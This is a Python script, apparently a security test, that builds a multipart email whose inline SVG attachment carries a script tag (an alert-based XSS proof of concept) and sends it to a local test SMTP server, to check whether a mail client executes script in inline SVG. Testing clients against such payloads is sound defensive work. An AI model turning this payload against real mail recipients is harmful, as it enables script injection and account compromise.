import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.image import MIMEImage

svg_content = '''<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject width="100" height="100">
    <div xmlns="http://www.w3.org/1999/xhtml">
      <script>alert('xss-svg-inline')</script>
    </div>
  </foreignObject>
</svg>'''

msg = MIMEMultipart('related')
msg['From'] = 'attacker@example.com'
msg['To'] = 'victim@example.com'
msg['Subject'] = 'SVG inline test'

html_body = '''<html><body>
<img src="cid:svgimage" />
</body></html>'''

msg.attach(MIMEText(html_body, 'html'))

img = MIMEImage(svg_content.encode(), 'svg+xml')
img.add_header('Content-ID', '<svgimage>')
img.add_header('Content-Disposition', 'inline', filename='test.svg')
msg.attach(img)

with smtplib.SMTP('localhost', 3025) as s:
    s.sendmail('attacker@example.com', 'victim@example.com', msg.as_string())
    print('sent')